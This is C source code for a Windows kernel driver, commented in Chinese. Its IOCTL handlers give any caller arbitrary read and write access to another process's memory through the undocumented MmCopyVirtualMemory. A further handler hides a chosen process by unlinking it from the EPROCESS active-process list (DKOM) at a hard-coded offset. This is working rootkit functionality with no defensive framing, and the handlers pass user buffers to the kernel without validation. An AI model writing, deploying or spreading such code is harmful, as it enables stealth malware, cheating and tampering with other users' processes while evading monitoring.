#include <ntifs.h>
#include <ntddk.h>
#include "ds_ioctl.h"

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath);
void DriverUnload(PDRIVER_OBJECT DriverObject);
NTSTATUS DispatchIoControl(PDEVICE_OBJECT DeviceObject, PIRP Irp);

// 声明未公开函数
NTSTATUS MmCopyVirtualMemory(
    PEPROCESS SourceProcess,
    PVOID SourceAddress,
    PEPROCESS TargetProcess,
    PVOID TargetAddress,
    SIZE_T BufferSize,
    KPROCESSOR_MODE PreviousMode,
    PSIZE_T ReturnSize
);

// 驱动级内存读写
NTSTATUS ReadWriteMemory(PDS_MEMORY_OP op, BOOLEAN is_write) {
    PEPROCESS target_process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)op->target_pid, &target_process);
    if (!NT_SUCCESS(status)) return status;

    SIZE_T return_size;
    if (is_write) {
        status = MmCopyVirtualMemory(IoGetCurrentProcess(), op->buffer, target_process, op->target_address, op->size, KernelMode, &return_size);
    } else {
        status = MmCopyVirtualMemory(target_process, op->target_address, IoGetCurrentProcess(), op->buffer, op->size, KernelMode, &return_size);
    }

    ObDereferenceObject(target_process);
    return status;
}

// 驱动级隐匿进程 (DKOM)
NTSTATUS HideProcess(ULONG pid) {
    PEPROCESS target_process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)pid, &target_process);
    if (!NT_SUCCESS(status)) return status;

    // 修改 EPROCESS 链表
    PLIST_ENTRY ActiveProcessLinks = (PLIST_ENTRY)((PUCHAR)target_process + 0x448); // 偏移量取决于 Windows 版本
    ActiveProcessLinks->Blink->Flink = ActiveProcessLinks->Flink;
    ActiveProcessLinks->Flink->Blink = ActiveProcessLinks->Blink;

    // 断开后将其链接回自身，防止某些扫描崩溃
    ActiveProcessLinks->Flink = ActiveProcessLinks;
    ActiveProcessLinks->Blink = ActiveProcessLinks;

    ObDereferenceObject(target_process);
    return STATUS_SUCCESS;
}

NTSTATUS DispatchIoControl(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_SUCCESS;
    ULONG control_code = stack->Parameters.DeviceIoControl.IoControlCode;
    PVOID buffer = Irp->AssociatedIrp.SystemBuffer;

    switch (control_code) {
        case IOCTL_DS_READ_MEMORY:
            status = ReadWriteMemory((PDS_MEMORY_OP)buffer, FALSE);
            break;
        case IOCTL_DS_WRITE_MEMORY:
            status = ReadWriteMemory((PDS_MEMORY_OP)buffer, TRUE);
            break;
        case IOCTL_DS_HIDE_PROCESS:
            status = HideProcess(*(ULONG*)buffer);
            break;
        default:
            status = STATUS_INVALID_DEVICE_REQUEST;
            break;
    }

    Irp->IoStatus.Status = status;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    DriverObject->DriverUnload = DriverUnload;
    
    UNICODE_STRING dev_name, sym_link;
    RtlInitUnicodeString(&dev_name, DS_DRIVER_DEVICE_NAME);
    RtlInitUnicodeString(&sym_link, DS_DRIVER_SYMBOLIC_LINK);

    PDEVICE_OBJECT dev_obj;
    IoCreateDevice(DriverObject, 0, &dev_name, FILE_DEVICE_UNKNOWN, FILE_DEVICE_SECURE_OPEN, FALSE, &dev_obj);
    IoCreateSymbolicLink(&sym_link, &dev_name);

    for (int i = 0; i < IRP_MJ_MAXIMUM_FUNCTION; i++)
        DriverObject->MajorFunction[i] = DispatchIoControl;

    return STATUS_SUCCESS;
}

void DriverUnload(PDRIVER_OBJECT DriverObject) {
    UNICODE_STRING sym_link;
    RtlInitUnicodeString(&sym_link, DS_DRIVER_SYMBOLIC_LINK);
    IoDeleteSymbolicLink(&sym_link);
    IoDeleteDevice(DriverObject->DeviceObject);
}
